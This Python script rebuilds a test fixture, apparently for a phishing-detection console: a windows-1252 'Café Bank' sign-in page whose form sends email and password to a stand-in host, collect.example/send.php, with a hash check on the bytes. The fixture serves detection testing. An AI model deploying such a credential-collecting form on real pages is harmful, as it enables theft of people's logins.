"""Rebuild the console's test inputs that are not in the repository.

Two rows of eval/console-inputs.json were captured from files that lived only in a
sandbox: a page served as windows-1252, and a saved copy of a real login page. The
first can be rebuilt byte for byte, so it is rebuilt here and its sha256 is checked
against the number in the measurement. The second cannot: it is a live page that
changes, so the measurement says so rather than pretending it is reproducible.

    python3 eval/console_fixtures.py --out DIR     # write the fixtures
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "console-inputs.json")

# windows-1252: 0xE9 is "é", which is not valid UTF-8. Written as latin-1 so the
# bytes are what a server would have sent, not what Python would encode today.
CP1252_PAGE = (
    "<html><head><title>Sign in - Caf\u00e9 Bank</title></head><body>\n"
    "<!-- page served as windows-1252, \u00e9 is not valid UTF-8 -->\n"
    '<form action="https://collect.example/send.php" method="post">'
    '<input type="email" name="email"><input type="password" name="pass"></form>\n'
    "</body></html>\n"
)
CP1252_SHA = "539dffdb04f711668e86dc5a474a68c2926a7ec231e29a2aa400e3f90b0fca0e"


def build(out_dir):
    os.makedirs(out_dir, exist_ok=True)
    body = CP1252_PAGE.encode("latin-1")
    digest = hashlib.sha256(body).hexdigest()
    if digest != CP1252_SHA:
        raise SystemExit("console fixture: the rebuilt page hashes to %s, not %s - the "
                         "template no longer matches the bytes that were measured"
                         % (digest, CP1252_SHA))
    path = os.path.join(out_dir, "kit-cp1252.html")
    with open(path, "wb") as fh:
        fh.write(body)
    return {"kit-cp1252.html": digest}


def main(argv=None):
    parser = argparse.ArgumentParser(description="rebuild the console fixtures that can be rebuilt")
    parser.add_argument("--out", required=True, help="directory to write the fixtures into")
    args = parser.parse_args(argv)
    written = build(args.out)
    print(json.dumps({"written": written, "out": args.out}, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
